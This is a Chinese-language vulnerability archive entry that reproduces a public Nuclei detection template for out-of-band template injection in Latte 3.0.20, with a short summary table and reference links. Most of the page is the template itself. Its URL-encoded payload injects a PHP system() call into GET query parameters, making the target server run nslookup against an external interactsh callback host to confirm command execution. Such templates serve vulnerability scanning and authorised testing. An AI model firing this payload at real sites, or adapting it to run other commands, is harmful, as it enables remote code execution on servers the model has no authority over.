---
title: 'latte-oob: Latte 3.0.20 - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Latte
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/latte-oob.yaml
biupoc_url: https://poc.biu.life/ti/PdCWZBsgNopm3u1b_SRKDsJlVPeC7dIZKPFUa3RSZlE1Ws8y3IRk_X_EztCa4E_EwOAfCWVZQ8GHkiUsOZPby1ZAuklFE-2VCOLukQ
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/latte-oob.yaml
---

# latte-oob: Latte 3.0.20 - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PdCWZBsgNopm3u1b_SRKDsJlVPeC7dIZKPFUa3RSZlE1Ws8y3IRk_X_EztCa4E_EwOAfCWVZQ8GHkiUsOZPby1ZAuklFE-2VCOLukQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Latte
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: latte-oob

info:
  name: Latte 3.0.20 - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://github.com/nette/latte
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%7Bphp%20system%28%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27%29%7D'

    skip-variables-check: true

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 490a00463044022078fe5868ed3f07d57ff1568b532dec7f8855261288485b83072754089d44e5360220703dbd6d6b317ce77d650197006d5499182f6972176f597db9147a38697de102:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_latte-oob-latte-3-0-20-out-of-band-template-injection.yaml`](../../pocs/2025/2025_latte-oob-latte-3-0-20-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/latte-oob.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/latte-oob.yaml
